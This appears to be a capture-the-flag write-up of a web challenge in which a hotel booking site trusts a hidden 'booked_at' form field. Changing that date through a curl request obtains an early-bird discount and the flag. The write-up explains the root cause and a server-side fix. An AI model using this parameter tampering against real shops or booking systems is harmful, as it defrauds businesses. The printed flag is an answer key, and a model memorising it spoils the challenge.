# WhoSaid — Client-Side Parameter Tampering

**Platform:** WEBVERSE 2026  
**Category:** Web Exploitation  
**Vulnerability:** Business Logic Flaw / Parameter Tampering  
**Impact:** Unauthorized Discount Application  
**Flag:** `WEBVERSE{c0eb74f202e266f0f8af92532a10461a}`

---

## 1. Challenge Overview

WhoSaid Onsen is a hotel booking application that offers different nightly rates depending on the booking date.

The homepage advertised an early-bird promotion:

| Booking Period | Nightly Rate |
|---|---:|
| May 1 – June 30, 2026 | $260 |
| Standard Rate | $380 |

The challenge involved investigating how the application determined which pricing rule applied to a booking.

I suspected that the booking date or discount eligibility might be controlled by a client-submitted parameter.

## 2. Analyzing the Booking Form

I opened the booking page and inspected its HTML source.

The form contained a hidden input:

```html
<input
    type="hidden"
    name="booked_at"
    value="2026-12-05">
```

The `booked_at` field appeared to represent the date when the booking was created.

However, because this value was supplied through an HTML form, it could be modified before submission.

This raised an important question:

**Was the server independently determining the booking date, or blindly trusting the client-provided value?**

## 3. Establishing the Normal Booking Behavior

I first submitted a normal booking without modifying the hidden field.

The application returned:

```text
Rate: $380 / night (standard)
Total: $760
```

The standard rate was applied because the supplied booking date was outside the early-bird promotion period.

This confirmed the normal pricing behavior.

## 4. Identifying the Business Logic Vulnerability

Since the `booked_at` field was client-controlled, I decided to modify it to a date inside the promotional period.

I selected:

```text
2026-06-15
```

This date falls within the advertised early-bird period.

The other booking details remained unchanged.

## 5. Exploitation

I submitted the modified booking directly to:

```text
/confirm.php
```

The following request reproduced the issue:

```bash
curl -X POST \
"https://a1c8f83d-8469-whosaid-9ce71.mystery-challenges.webverselabs-pro.com/confirm.php" \
-d "room=cedar&checkin=2026-12-26&nights=2&guest=Alice&booked_at=2026-06-15"
```

The server accepted the modified date and applied the early-bird discount.

The confirmation displayed:

```text
Early-bird rate applied — $260 / night
Total: $520
```

Although the actual booking was submitted in December, the application calculated the price using the manipulated June booking date.

## 6. Retrieving the Flag

The confirmation response also revealed the challenge flag:

```text
WEBVERSE{c0eb74f202e266f0f8af92532a10461a}
```

## 7. Root Cause

The application trusted a client-supplied `booked_at` value when deciding which pricing rule to apply.

A vulnerable implementation may resemble:

```php
$booked_at = $_POST['booked_at'];

if (
    $booked_at >= '2026-05-01' &&
    $booked_at <= '2026-06-30'
) {
    $rate = 260;
} else {
    $rate = 380;
}
```

Because the server did not independently determine the booking timestamp, users could manipulate the value and obtain a discount they were no longer eligible for.

## 8. Recommended Fix

Generate the booking timestamp on the server instead of trusting a hidden form field.

For example:

```php
$booked_at = new DateTimeImmutable('now', new DateTimeZone('UTC'));
```

Then calculate discount eligibility using the server-generated timestamp.

Additional security recommendations:

- Never trust hidden form fields for security-sensitive decisions.
- Perform all pricing calculations server-side.
- Validate booking dates independently.
- Keep promotional eligibility logic on the backend.
- Recalculate totals during confirmation rather than accepting client-submitted prices.

## 9. Key Takeaway

This challenge demonstrated that hidden HTML fields are not secure storage.

A hidden input is still user-controlled input and can be modified through browser developer tools, intercepting proxies, or direct HTTP requests.

**Security-sensitive business decisions must always be enforced on the server.**

---

**Flag:** `WEBVERSE{c0eb74f202e266f0f8af92532a10461a}`
